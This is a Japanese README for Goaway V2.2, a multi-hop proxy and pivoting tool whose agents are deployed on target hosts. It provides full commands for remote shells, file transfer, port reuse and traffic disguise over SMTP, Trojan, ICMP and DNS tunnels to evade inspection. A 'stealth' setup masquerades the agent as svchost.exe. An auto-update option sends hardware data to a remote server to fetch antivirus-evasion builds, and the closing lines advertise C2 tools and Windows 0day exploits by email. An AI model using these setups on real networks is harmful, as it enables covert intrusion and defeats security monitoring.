# Goaway

> ペネトレーションテストとセキュリティ研究のために深く開発されたマルチホッププロキシツール

[English](README.md) | [中文](README_CN.md) | [Deutsch](README_DE.md) | [Français](README_FR.md) | **[日本語](README_JP.md)** | [한국어](README_KO.md) | [Русский](README_RU.md)

Goaway V2.2は、複数回のセキュリティ強化、プロトコル偽装向上、機能拡張を経た深層カスタムバージョンです。既存のアーキテクチャを維持しながら、SMTPトラフィック偽装、HMAC-SHA256事前認証、HKDF鍵導出、CRC32メッセージ完全性、HTTPプロキシ、自動更新などの高度な機能を追加し、より厳格なトラフィック監査とセキュリティ検知環境に適しています。

---

---

## 機能

### オリジナル機能

- コマンド補完と履歴を備えた使いやすい管理インターフェース
- 明確なノードトポロジー管理
- 豊富なノード情報表示
- ノード間のアクティブ/パッシブ接続
- ノード間の再接続サポート
- SOCKS5/HTTPプロキシ経由でのノード接続
- SSHトンネル経由でのノード接続
- ノード間トラフィックのTCP/WS/SMTP選択可能
- UDP/TCPおよびIPv4/IPv6対応マルチホップSOCKS5プロキシ
- SSH経由での任意ホストアクセス
- リモートシェル
- ファイルアップロード/ダウンロード
- ローカル/リモートポートマッピング
- ポート再利用
- 必要に応じたサービスの開始/停止
- ノード間の相互認証
- TLS/AES-256-GCMによるトラフィック暗号化
- マルチプラットフォーム対応 (Linux/Mac/Windows/MIPS/ARM)

### 強化フェーズ 2

- **SMTPトラフィック偽装**: ノード間トラフィックがSMTPメールセッションとして表示され、DPI/トラフィック監査を回避
- **管理ハートビート間隔調整**: `--heartbeat-interval`パラメータ、デフォルト10秒
- **エージェント遅延オンライン**: `--delay`パラメータ、初回接続前に0〜N秒ランダム待機
- **バナーバージョンタグ**: V2.2

### 強化フェーズ 3

- **HMAC-SHA256事前認証**: MD5を置き換え、タイムスタンプアンチリプレイを導入 (±60秒ウィンドウ)
- **HKDF-SHA256鍵導出**: ゼロパディングを置き換え、AES鍵空間を強化
- **CRC32メッセージ完全性チェック**: ヘッダーチェックサムフィールド追加
- **強化SMTP偽装**: 複数行250応答、crypto/rand乱数、メールヘッダーランダム化、`--smtp-domain`/`--smtp-jitter`パラメータ
- **カスタムWebSocketパス**: `--ws-path`/`--ws-protocol`パラメータ、再帰深度制限 (最大8)
- **YAML設定ファイルサポート**: `--config`パラメータ
- **トークンバケット帯域幅制限**: `--bandwidth`パラメータ
- **構造化ロギングシステム**: `--log-level`/`--log-file`パラメータ
- **HTTPプロキシサポート**: CONNECTメソッド対応`httpproxy`コマンド
- **グレースフルシャットダウン**: `--grace-timeout`パラメータ
- **ファイル転送MD5検証**: アップロード/ダウンロード時の自動整合性チェック
- **シェルタイムアウト制御**: `--shell-timeout`パラメータ
- **プロセス名偽装**: `--procname`パラメータ
- **カスタムTLS証明書**: `--cert`/`--key`パラメータ
- **SOCKS5 TCPBind**: 完全なRFC 1928実装
- **回避自動更新**: `--update`パラメータ

### 強化フェーズ 4

- **Trojanプロトコル**: TLS/HTTPSトラフィック特性を完全に再利用し、DPIによる識別がほぼ不可能、マルチレイヤーファイアウォールシナリオで最大浸透能力
- **VMess/VLESSプロトコル**: TCP/WSトランスポート、TLS暗号化、トラフィック偽装、多重化をサポート; マルチレベルシナリオでバランスの取れた性能と隠密性
- **SSHトンネル強化**: ProxyJump/ProxyCommandマルチホップカスケード、双方向ポートフォワーディング、SSH over HTTPS、証明書認証、ControlMaster多重化
- **WireGuardレイヤー3トンネル**: 軽量高性能、ネイティブ暗号化 (ChaCha20-Poly1305)、NATトラバーサル、マルチレベルピアカスケード
- **IPSec (IKEv2) レイヤー3トンネル**: コンプライアンスグレード、AES-256-GCM強力暗号化、きめ細かいアクセス制御、マルチレベルトンネルネスト、デッドピア検出/リキー、NATトラバーサル
- **ICMPトンネル**: ICMPのみが許可される極端なシナリオ; ICMP Echoパケットでプロキシトラフィックをカプセル化しマルチレベル浸透
- **DNSトンネル**: DoH/DoT暗号化DNSフォワーディング + DNSパケットカプセル化でプロキシトラフィックを転送、DNSハイジャックと極端なシナリオの浸透を解決

---

## ビルド

### Makefile使用

```bash
make              # 全プラットフォームビルド
make linux_admin  # Linux adminのみビルド
make linux_agent  # Linux agentのみビルド
make windows_admin # Windows adminのみビルド
make windows_agent # Windows agentのみビルド
```

### 手動ビルド

```bash
# Windows x64
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_admin.exe admin/admin_win.go
CGO_ENABLED=0 GOOS=windows GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_agent.exe agent/agent.go

# Linux x64
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_admin admin/admin.go
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath -ldflags "-w -s" -o goaway_agent agent/agent.go
```

---

## 使用方法

### 役割

Goawayには2つの役割があります:

- `admin` — オペレーターが使用するコントローラー
- `agent` — ターゲットホストにデプロイされるノード

### 用語定義

- **ノード**: `admin`または`agent`
- **アクティブモード**: 現在のノードが別のノードにアクティブに接続
- **パッシブモード**: 現在のノードが特定のポートでリッスンし、別のノードの接続を待機
- **アップストリーム**: 現在のノードと親ノード間のトラフィック
- **ダウンストリーム**: 現在のノードとすべての子ノード間のトラフィック

### クイックスタート

```bash
# Adminパッシブリッスン
./goaway_admin -l 9999 -s 123

# Agentアクティブ接続
./goaway_agent -c <admin_ip>:9999 -s 123
```

---

## パラメータリファレンス

### Adminパラメータ

| パラメータ | 説明 |
|-----------|------|
| `-l` | パッシブモードリッスンアドレス `[ip]:<port>` |
| `-s` | 通信暗号化キー、全ノードで一致する必要あり |
| `-c` | アクティブモードターゲットノードアドレス |
| `--socks5-proxy` | SOCKS5プロキシアドレス |
| `--socks5-proxyu` | SOCKS5プロキシユーザー名 |
| `--socks5-proxyp` | SOCKS5プロキシパスワード |
| `--http-proxy` | HTTPプロキシアドレス |
| `--down` | ダウンストリームプロトコルタイプ、デフォルトraw、オプション: `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--tls-enable` | TLS暗号化有効化 |
| `--domain` | TLS SNI / WebSocketドメイン名 |
| `--heartbeat` | ハートビートパケット有効化 |
| `-smtp` | ダウンストリームSMTP偽装 (`--down smtp`と同等) |
| `--heartbeat-interval` | ハートビート間隔 (秒、デフォルト: 10、`--heartbeat`と併用) |
| `--cert` | TLS証明書ファイルパス |
| `--key` | TLSキーファイルパス |
| `--smtp-domain` | SMTP偽装ドメイン |
| `--smtp-jitter` | SMTP送信ジッター (ms、デフォルト: 60) |
| `--ws-path` | WebSocketアップグレードパス (デフォルト: `/api/v1/stream`) |
| `--ws-protocol` | WebSocketサブプロトコル |
| `--config` | YAML設定ファイルパス |
| `--bandwidth` | 帯域幅制限 (例: `100KB`、`1MB`) |
| `--log-level` | ログレベル: silent/error/warn/info/debug |
| `--log-file` | ログファイルパス |
| `--grace-timeout` | グレースフルシャットダウンタイムアウト (秒、デフォルト: 5) |
| `--update` | VIP回避自動更新有効化 |
| `--trojan-pass` | Trojanプロトコルパスワード |
| `--trojan-sni` | Trojan TLS SNIドメイン |
| `--vmess-uuid` | VMessプロトコルUUID |
| `--vmess-alterid` | VMess alter ID (デフォルト: 0) |
| `--vmess-security` | VMessセキュリティ: aes-128-gcm/chacha20-poly1305/auto |
| `--vless-uuid` | VLESSプロトコルUUID |
| `--vless-flow` | VLESSフロー制御 (例: xtls-rprx-vision) |
| `--ssh-proxyjump` | SSH ProxyJumpチェーン (user@host:port,...) |
| `--ssh-over-https` | SSHをHTTPSトンネルでラップ |
| `--ssh-cert` | SSH証明書ファイルパス |
| `--ssh-mux` | SSH ControlMaster多重化有効化 |
| `--wg-privatekey` | WireGuard秘密鍵 |
| `--wg-publickey` | WireGuardピア公開鍵 |
| `--wg-endpoint` | WireGuardピアエンドポイントアドレス |
| `--wg-allowedips` | WireGuard許可IP (デフォルト: 0.0.0.0/0) |
| `--wg-listenport` | WireGuardローカルリッスンポート |
| `--wg-keepalive` | WireGuardキープアライブ間隔 (秒、デフォルト: 25) |
| `--ipsec-presharedkey` | IPSec事前共有鍵 |
| `--ipsec-leftcert` | IPSec左証明書パス |
| `--ipsec-rightcert` | IPSec右証明書パス |
| `--ipsec-ike` | IPSec IKEプロポーザル (デフォルト: aes256gcm16-sha2_256-modp2048) |
| `--ipsec-esp` | IPSec ESPプロポーザル (デフォルト: aes256gcm16-sha2_256) |
| `--icmp-server` | ICMPトンネルサーバーアドレス |
| `--icmp-size` | ICMPトンネルパケットサイズ (デフォルト: 1024) |
| `--dns-domain` | DNSトンネルドメイン名 |
| `--dns-doh` | DNS over HTTPS使用 |
| `--dns-dot` | DNS over TLS使用 |
| `--dns-upstream` | DNSアップストリームサーバーアドレス |

### Agentパラメータ

| パラメータ | 説明 |
|-----------|------|
| `-l` | パッシブモードリッスンアドレス `[ip]:<port>` |
| `-s` | 通信暗号化キー |
| `-c` | アクティブモードターゲットノードアドレス |
| `--socks5-proxy` | SOCKS5プロキシアドレス |
| `--socks5-proxyu` | SOCKS5プロキシユーザー名 |
| `--socks5-proxyp` | SOCKS5プロキシパスワード |
| `--http-proxy` | HTTPプロキシアドレス |
| `--reconnect` | 再接続間隔 (秒) |
| `--rehost` | ポート再利用IPアドレス |
| `--report` | ポート再利用ポート番号 |
| `--up` | アップストリームプロトコルタイプ、デフォルトraw、オプション: `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--down` | ダウンストリームプロトコルタイプ、デフォルトraw、オプション: `ws`/`smtp`/`trojan`/`vmess`/`vless`/`ssh`/`wireguard`/`ipsec`/`icmp`/`dns` |
| `--cs` | シェルエンコーディング、デフォルトutf-8、オプション: gbk |
| `--tls-enable` | TLS暗号化有効化 |
| `--domain` | TLS SNI / WebSocketドメイン名 |
| `-smtp` | アップストリームSMTP偽装 (`--up smtp`と同等) |
| `--delay` | 初回接続前に0〜N秒ランダム待機 |
| `--cert` | TLS証明書ファイルパス |
| `--key` | TLSキーファイルパス |
| `--smtp-domain` | SMTP偽装ドメイン |
| `--smtp-jitter` | SMTP送信ジッター (ms、デフォルト: 60) |
| `--ws-path` | WebSocketアップグレードパス (デフォルト: `/api/v1/stream`) |
| `--ws-protocol` | WebSocketサブプロトコル |
| `--config` | YAML設定ファイルパス |
| `--bandwidth` | 帯域幅制限 (例: `100KB`、`1MB`) |
| `--log-level` | ログレベル: silent/error/warn/info/debug |
| `--log-file` | ログファイルパス |
| `--grace-timeout` | グレースフルシャットダウンタイムアウト (秒、デフォルト: 5) |
| `--shell-timeout` | シェルコマンドタイムアウト (秒、0=無制限) |
| `--procname` | プロセス名偽装 |
| `--update` | VIP回避自動更新有効化 |
| `--trojan-pass` | Trojanプロトコルパスワード |
| `--trojan-sni` | Trojan TLS SNIドメイン |
| `--vmess-uuid` | VMessプロトコルUUID |
| `--vmess-alterid` | VMess alter ID (デフォルト: 0) |
| `--vmess-security` | VMessセキュリティ: aes-128-gcm/chacha20-poly1305/auto |
| `--vless-uuid` | VLESSプロトコルUUID |
| `--vless-flow` | VLESSフロー制御 (例: xtls-rprx-vision) |
| `--ssh-proxyjump` | SSH ProxyJumpチェーン (user@host:port,...) |
| `--ssh-over-https` | SSHをHTTPSトンネルでラップ |
| `--ssh-cert` | SSH証明書ファイルパス |
| `--ssh-mux` | SSH ControlMaster多重化有効化 |
| `--wg-privatekey` | WireGuard秘密鍵 |
| `--wg-publickey` | WireGuardピア公開鍵 |
| `--wg-endpoint` | WireGuardピアエンドポイントアドレス |
| `--wg-allowedips` | WireGuard許可IP (デフォルト: 0.0.0.0/0) |
| `--wg-listenport` | WireGuardローカルリッスンポート |
| `--wg-keepalive` | WireGuardキープアライブ間隔 (秒、デフォルト: 25) |
| `--ipsec-presharedkey` | IPSec事前共有鍵 |
| `--ipsec-leftcert` | IPSec左証明書パス |
| `--ipsec-rightcert` | IPSec右証明書パス |
| `--ipsec-ike` | IPSec IKEプロポーザル (デフォルト: aes256gcm16-sha2_256-modp2048) |
| `--ipsec-esp` | IPSec ESPプロポーザル (デフォルト: aes256gcm16-sha2_256) |
| `--icmp-server` | ICMPトンネルサーバーアドレス |
| `--icmp-size` | ICMPトンネルパケットサイズ (デフォルト: 1024) |
| `--dns-domain` | DNSトンネルドメイン名 |
| `--dns-doh` | DNS over HTTPS使用 |
| `--dns-dot` | DNS over TLS使用 |
| `--dns-upstream` | DNSアップストリームサーバーアドレス |

---

## SMTPトラフィック偽装

### 動作原理

ノード間TCPトラフィックがネットワーク上でSMTPメールセッションとして表示され、DPI、トラフィック監査、またはセキュリティデバイスを「正常なメール送信」として通過する可能性が高くなります。

| フェーズ | 説明 |
|---------|------|
| ハンドシェイク | サーバーが`220 ... ESMTP`を送信、クライアントが`EHLO <random>`を送信、サーバーが複数行`250-XXX`で応答 |
| 各メッセージ | `MAIL FROM` / `RCPT TO` / `DATA`、本文にランダムなSubject + base64(payload)、`\r\n.\r\n`で終了 |
| タイミング | 送信前に0〜Nmsのランダム遅延 (`--smtp-jitter`)、タイミングパターンを破壊 |

### 使用時の注意

AdminとAgent**は両方ともSMTPを使用する必要があります** (一方をSMTP、もう一方をrawに混用することはできません)。

```bash
# Admin
./goaway_admin -l 9999 -s 123 --smtp

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --smtp
```

### SMTP強化パラメータ

```bash
# カスタムメールドメイン
./goaway_admin -l 9999 -s 123 --smtp --smtp-domain mail.example.com

# カスタム送信ジッター範囲
./goaway_agent -c 192.168.1.100:9999 -s 123 --smtp --smtp-jitter 120
```

**YAML設定**: `config/smtp_tls.yaml`

```bash
./goaway_admin --config config/smtp_tls.yaml
./goaway_agent --config config/smtp_tls.yaml
```

---

## VIP自動回避アップデート

`--update`パラメータを有効にすると、VIP回避更新権限のハードウェア情報をリアルタイムVIP回避バージョンアップデートサーバーに自動送信します。Falcon、FireEye、Trend Micro、Kasperskyなどのセキュリティソフトウェアの検出を回避できる更新をダウンロードできます。

```bash
# デフォルトのアップデートサーバーを使用
./goaway_agent --update

./goaway_admin --update
```

---

## セキュリティ機能

### Trojanプロトコル

TLS/HTTPSトラフィック特性を完全に再利用し、DPIによる識別をほぼ不可能にします。TrojanはSHA224パスワードハッシュで認証し、トラフィックは標準HTTPSとして表示されます。

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down trojan --trojan-pass mypassword --trojan-sni example.com

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up trojan --trojan-pass mypassword --trojan-sni example.com
```

**YAML設定**: `config/trojan.yaml`

```bash
./goaway_admin --config config/trojan.yaml
./goaway_agent --config config/trojan.yaml
```

### VMess/VLESSプロトコル

VMessはAES-128-GCM/Chacha20-Poly1305暗号化をサポートします。VLESSは外部TLS暗号化に依存し、軽量で効率的です。

```bash
# VMess
./goaway_agent -c 192.168.1.100:9999 -s 123 --up vmess --vmess-uuid "uuid-here" --vmess-security aes-128-gcm

# VLESS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up vless --vless-uuid "uuid-here" --vless-flow xtls-rprx-vision
```

**YAML設定**: `config/vmess.yaml` / `config/vless.yaml`

```bash
./goaway_agent --config config/vmess.yaml
./goaway_agent --config config/vless.yaml
```

### SSHトンネル強化

ProxyJumpマルチホップカスケード、SSH over HTTPS、証明書認証、ControlMaster多重化をサポートします。

```bash
# ProxyJumpマルチホップカスケード
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-proxyjump "user1@jump1:22,user2@jump2:22"

# SSH over HTTPS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-over-https

# 証明書認証 + 多重化
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ssh --ssh-cert /path/to/cert --ssh-mux
```

**YAML設定**: `config/ssh_tunnel.yaml`

```bash
./goaway_agent --config config/ssh_tunnel.yaml
```

### WireGuardレイヤー3トンネル

軽量高性能、ネイティブChaCha20-Poly1305暗号化、強力なNATトラバーサル能力。

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down wireguard --wg-privatekey <key> --wg-publickey <peer-key> --wg-endpoint 192.168.1.100:51820

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up wireguard --wg-privatekey <key> --wg-publickey <peer-key> --wg-endpoint 10.0.0.1:51820
```

**YAML設定**: `config/wireguard.yaml`

```bash
./goaway_admin --config config/wireguard.yaml
./goaway_agent --config config/wireguard.yaml
```

### IPSec (IKEv2) レイヤー3トンネル

コンプライアンスシナリオに必要、AES-256-GCM強力暗号化、デッドピア検出/リキー、NATトラバーサルをサポートします。

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down ipsec --ipsec-presharedkey mypsk --ipsec-ike aes256gcm16-sha2_256-modp2048

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ipsec --ipsec-presharedkey mypsk
```

**YAML設定**: `config/ipsec.yaml`

```bash
./goaway_admin --config config/ipsec.yaml
./goaway_agent --config config/ipsec.yaml
```

### ICMPトンネル

ICMPのみが許可される極端なシナリオ; ICMP Echoパケットでプロキシトラフィックをカプセル化。

```bash
# Admin
./goaway_admin -l 9999 -s 123 --down icmp --icmp-server 0.0.0.0

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --up icmp --icmp-server 192.168.1.100
```

**YAML設定**: `config/icmp.yaml`

```bash
./goaway_admin --config config/icmp.yaml
./goaway_agent --config config/icmp.yaml
```

### DNSトンネル

DoH/DoT暗号化DNSフォワーディングおよびDNSパケットカプセル化でプロキシトラフィック転送をサポートします。

```bash
# DNSトンネル
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com

# DoH暗号化DNS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com --dns-doh --dns-upstream dns.google

# DoT暗号化DNS
./goaway_agent -c 192.168.1.100:9999 -s 123 --up dns --dns-domain tunnel.example.com --dns-dot --dns-upstream dns.google
```

**YAML設定**: `config/dns.yaml`

```bash
./goaway_agent --config config/dns.yaml
```

### HMAC-SHA256事前認証

元のMD5認証をHMAC-SHA256に置き換え、32バイトの認証トークンを生成し、アンチリプレイ保護のために8バイトのタイムスタンプを導入します (±60秒ウィンドウ)。

### HKDF-SHA256鍵導出

AES鍵導出がゼロパディングからHKDF-SHA256にアップグレードされ、`goaway-aes-key`をソルトとして、`V2.2`をinfoパラメータとして使用し、鍵空間を大幅に強化します。

### CRC32メッセージ完全性

メッセージヘッダーにチェックサムフィールドが含まれ、`ConstructData`時に計算され、`DeconstructData`時に検証され、メッセージの完全性を確保します。

### カスタムTLS証明書

動的に生成された証明書の代わりにカスタムTLS証明書をサポートし、隠密性を向上:

```bash
# Admin
./goaway_admin -l 9999 -s 123 --tls-enable --cert config/server.crt --key config/server.key

# Agent
./goaway_agent -c 192.168.1.100:9999 -s 123 --tls-enable --domain example.com --cert ca.crt
```

**YAML設定**: `config/smtp_tls.yaml` (TLS設定例を含む)

---

## ポート再利用

### SO_REUSEPORT/SO_REUSEADDRモード

主にWindowsとmacOSをサポートします。Linuxも動作しますが、より多くの制限があります。

```bash
# Admin
./goaway_admin -c 192.168.0.105:80 -s 123

# Agent
./goaway_agent --report 80 --rehost 192.168.0.105 -s 123
```

**YAML設定**: `config/port_reuse.yaml`

```bash
./goaway_agent --config config/port_reuse.yaml
```

### IPTABLESモード

Linuxのみ、root権限が必要。

```bash
# Agent
./goaway_agent --report 22 -l 10000 -s 123

# ポート再利用ルールを有効化
python script/reuse.py --start --rhost xxx.xxx.xxx.xxx --rport 22

# ポート再利用ルールを無効化
python script/reuse.py --stop --rhost xxx.xxx.xxx.xxx --rport 22
```

---

## マルチレベルネットワーク構築

```bash
# ステップ1: Adminリッスン
./goaway_admin -l 9999 -s 123

# ステップ2: Agent-1がAdminに接続
./goaway_agent -c 127.0.0.1:9999 -s 123

# ステップ3: Agent-2がパッシブリッスン
./goaway_agent -l 10000 -s 123

# ステップ4: AdminコンソールでAgent-2をネットワークに追加
# 入力: use 0 -> connect <agent2_ip>:10000

# ステップ5: またはAgent-1に新しいポートでリッスンさせる
# 入力: use 0 -> listen -> 1.Normal Passiveを選択 -> 10001を入力

# ステップ6: Agent-3がAgent-1に接続
./goaway_agent -c 127.0.0.1:10001 -s 123
```

---

## 完全な使用例

### SMTP + TLS + ハートビート

```bash
# Admin (1592でリッスン、キー123、SMTP + TLS + ハートビート)
./goaway_admin -l 1592 -s 123 --smtp --tls-enable --heartbeat --heartbeat-interval 30

# Agent (192.168.1.100:1592に接続、接続前に0〜120秒遅延)
./goaway_agent -c 192.168.1.100:1592 -s 123 --smtp --tls-enable --domain 192.168.1.100 --delay 120
```

### WebSocket + カスタムパス + 帯域幅制限

```bash
# Admin
./goaway_admin -l 8080 -s 123 --down ws --ws-path /api/chat --bandwidth 100KB

# Agent
./goaway_agent -c 192.168.1.100:8080 -s 123 --up ws --ws-path /api/chat
```

**YAML設定**: `config/websocket.yaml`

```bash
./goaway_admin --config config/websocket.yaml
./goaway_agent --config config/websocket.yaml
```

### ステルス浸透設定

```bash
# プロセス偽装 + 遅延オンライン + サイレントロギング
./goaway_agent -c 192.168.1.100:9999 -s 123 --up smtp --smtp-domain mail.corporate.com --tls-enable --domain mail.corporate.com --procname svchost.exe --delay 300 --log-level silent --bandwidth 200KB
```

**YAML設定**: `config/stealth.yaml`

```bash
./goaway_agent --config config/stealth.yaml
```

### プロキシチェーン設定

```bash
# SOCKS5プロキシ経由で接続
./goaway_agent -c 192.168.1.100:9999 -s 123 --up ws --socks5-proxy 127.0.0.1:1080 --socks5-proxyu user --socks5-proxyp pass
```

**YAML設定**: `config/proxy_chain.yaml`

```bash
./goaway_agent --config config/proxy_chain.yaml
```

### マルチレベルネットワーク設定

**YAML設定**: `config/multi_hop.yaml` / `config/basic.yaml`

```bash
# 基本設定でAdmin
./goaway_admin --config config/basic.yaml

# マルチホップ設定でAgent
./goaway_agent --config config/multi_hop.yaml
```

### YAML設定ファイル概要

すべての設定ファイルは`config/`ディレクトリにあり、`--config`パラメータでロードします:

| 設定ファイル | 説明 | 役割 |
|-------------|------|------|
| `config/basic.yaml` | 基本Admin/Agent設定 | Admin |
| `config/smtp_tls.yaml` | SMTP + TLS + ハートビート設定 | Admin/Agent |
| `config/websocket.yaml` | WebSocketカスタムパス + 帯域幅制限 | Admin/Agent |
| `config/trojan.yaml` | Trojanプロトコル設定 | Admin/Agent |
| `config/vmess.yaml` | VMessプロトコル設定 | Agent |
| `config/vless.yaml` | VLESSプロトコル設定 | Agent |
| `config/ssh_tunnel.yaml` | SSHトンネル設定 | Agent |
| `config/wireguard.yaml` | WireGuardレイヤー3トンネル設定 | Admin/Agent |
| `config/ipsec.yaml` | IPSec (IKEv2) トンネル設定 | Admin/Agent |
| `config/icmp.yaml` | ICMPトンネル設定 | Admin/Agent |
| `config/dns.yaml` | DNSトンネル設定 (DoH/DoT含む) | Agent |
| `config/multi_hop.yaml` | マルチホップ混合プロトコル設定 | Admin/Agent |
| `config/stealth.yaml` | ステルス浸透設定 (プロセス偽装 + 遅延 + サイレント) | Agent |
| `config/port_reuse.yaml` | ポート再利用設定 | Agent |
| `config/proxy_chain.yaml` | SOCKS5/HTTPプロキシチェーン設定 | Agent |

```yaml
# config/basic.yaml例
listen: "9999"
secret: "mypassword"
heartbeat: true
heartbeat_interval: 30
log_level: "warn"
grace_timeout: 5
```

```bash
./goaway_admin --config config/basic.yaml
```

---

## コマンドリファレンス

### メインパネルコマンド

| コマンド | 説明 |
|---------|------|
| `help` | ヘルプ情報を表示 |
| `detail` | 接続ノードの詳細を表示 |
| `topo` | ノードトポロジーを表示 |
| `use <id>` | ターゲットノードを選択 |
| `exit` | Goawayを終了 |

### ノードパネルコマンド

| コマンド | 説明 |
|---------|------|
| `help` | ヘルプ情報を表示 |
| `status` | ノードステータスを表示 (socks/forward/backward) |
| `listen` | 現在のノードでポートリッスンを開始 |
| `addmemo <string>` | 現在のノードにメモを追加 |
| `delmemo` | 現在のノードのメモを削除 |
| `ssh <ip:port>` | 現在のノード経由でSSHを開始 |
| `shell` | 現在のノードでインタラクティブシェルを開始 |
| `socks <lport> [user] [pass]` | SOCKS5サーバーを開始 |
| `stopsocks` | SOCKS5サービスを停止 |
| `httpproxy <lport>` | HTTPプロキシを開始 |
| `connect <ip:port>` | 新しいノードに接続 |
| `sshtunnel <ip:sshport> <agent port>` | SSHトンネルでトポロジーにノードを追加 |
| `upload <local> <remote>` | 現在のノードにファイルをアップロード |
| `download <remote> <local>` | 現在のノードからファイルをダウンロード |
| `forward <lport> <ip:port>` | ローカルポートを特定のリモートip:portにフォワード |
| `stopforward` | フォワードサービスを停止 |
| `backward <rport> <lport>` | リモートポート(agent)をローカルポート(admin)にバックワードフォワード |
| `stopbackward` | バックワードサービスを停止 |
| `shutdown` | 現在のノードを終了 |
| `back` | 親パネルに戻る |
| `exit` | Goawayを終了 |

---

## 再接続メカニズム

- `--reconnect`なしでアクティブモードで開始されたノードは、親ノードがオフラインになるとアクティブに切断します
- `--reconnect`が設定されたノードは、指定された間隔で再接続を試みます
- パッシブモードで開始されたノードはアクティブに切断せず、指定されたポートで再リッスンします
- 再接続時は常に、欠落したブランチの**ヘッドノード**に接続してください

---

## 重要な注意事項

1. **TLS一貫性**: AdminとAgentは両方とも`--tls-enable`を有効または無効にする必要があります
2. **SMTP一貫性**: 両端はSMTPまたはrawを一貫して選択する必要があります; 混用は許可されません
3. **ドメイン名**: Agentの`--domain`はAdminのIPまたはドメイン名にする必要があります (TLS SNI用)
4. **IPTABLESクリーンアップ**: `kill -9`ではiptablesルールを自動的にクリーンアップできません; 手動で`reuse.py --stop`を実行してください
5. **ノードオフライン**: ノードがオフラインになると、関連するすべてのsocks/forward/backwardサービスが強制停止されます
6. **ファイル検証**: アップロード/ダウンロードファイルはMD5整合性チェックで自動的に検証されます
7. **プロセス偽装**: `--procname`で表示されるプロセス名を変更し、隠密性を向上できます

---

## 技術アーキテクチャ

```
┌─────────────┐         ┌─────────────┐         ┌─────────────┐
│   Admin     │◄───────►│   Agent-1   │◄───────►│   Agent-2   │
│ (コントローラー)│         │   (ノード)   │         │ (子ノード)   │
└─────────────┘         └─────────────┘         └─────────────┘
```

### コアモジュール

| モジュール | パス | 説明 |
|-----------|------|------|
| AES-256-GCM暗号化 | `crypto/aes.go` | HKDF-SHA256鍵導出 + AES-GCM暗号化/復号 |
| Gzip圧縮 | `crypto/gzip.go` | データ圧縮/展開 |
| 事前認証 | `share/preauth.go` | HMAC-SHA256 + タイムスタンプアンチリプレイ |
| 通信プロトコル | `protocol/` | Raw/WebSocket/SMTP/Trojan/VMess/VLESS/SSH/WireGuard/IPSec/ICMP/DNS |
| SOCKS5プロキシ | `admin/handler/socks.go` + `agent/handler/socks.go` | 完全なRFC 1928実装 |
| HTTPプロキシ | `admin/handler/httpproxy.go` | CONNECTメソッドサポート |
| トポロジー管理 | `admin/topology/topology.go` | ツリーベースのノードトポロジー |
| ポート再利用 | `agent/initial/method.go` | SO_REUSEPORT + IPTABLES |
| VIP回避アップデート | `share/updater.go` | VIP回避アップデートチェック |
| 設定 | `share/config.go` | YAML設定パース |
| ロギング | `share/logger.go` | 構造化ロギング |
| 帯域幅制御 | `share/ratelimit.go` | トークンバケットレート制限 |
| プロセス偽装 | `share/stealth.go` | プロセス名変更 |

---

# VIP自動回避アップデートの有効化方法

`--update`パラメータを有効にすると、VIP回避更新権限のハードウェア情報をリアルタイムVIP回避バージョンアップデートサーバーに自動送信します。Falcon、FireEye、Trend Micro、Kasperskyなどのセキュリティソフトウェアの検出を回避できる更新をダウンロードできます。

- 新機能リクエストは`RutgerFlohil1@gmail.com`までご連絡ください
- VIP回避アップデートアクセスの有効化は`RutgerFlohil1@gmail.com`までご連絡ください
- C2ツール、Windows 0dayエクスプロイトは`RutgerFlohil1@gmail.com`までご連絡ください
